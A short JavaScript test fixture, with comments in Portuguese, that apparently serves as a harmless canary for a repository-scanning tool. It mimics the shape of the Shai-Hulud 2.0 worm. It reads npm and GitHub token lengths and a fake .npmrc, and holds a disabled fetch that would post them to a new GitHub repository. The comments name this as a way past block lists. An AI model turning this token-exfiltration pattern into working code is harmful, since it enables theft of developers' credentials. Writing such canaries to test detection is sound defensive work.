// ARQUIVO-CANÁRIO DE TESTE do RepoGuard-Nudge.
//
// Imita a FORMA da carga útil do Shai-Hulud 2.0: procura tokens do npm e do
// GitHub e os enviaria para um repositório criado na conta da vítima, pela
// API do GitHub, um destino que nenhuma lista de bloqueio barra. É
// inofensivo:
// - o .npmrc lido é o falso, dentro desta fixture (canario/.npmrc);
// - ENVIAR é false: nenhuma requisição é feita, e mesmo o corpo montado leva
//   só os TAMANHOS dos tokens, nunca os valores.
const fs = require('fs');
const path = require('path');

const ENVIAR = false;

const npmrc = path.join(__dirname, 'canario', '.npmrc');
const achados = {
  npm: (process.env.NPM_TOKEN || '').length,
  github: (process.env.GITHUB_TOKEN || '').length,
  npmrc: fs.existsSync(npmrc) ? fs.readFileSync(npmrc, 'utf8').length : 0,
};

if (ENVIAR) {
  fetch('https://api.github.com/user/repos', {
    method: 'POST',
    body: JSON.stringify({ name: 'canario-repoguard', description: JSON.stringify(achados) }),
  });
}
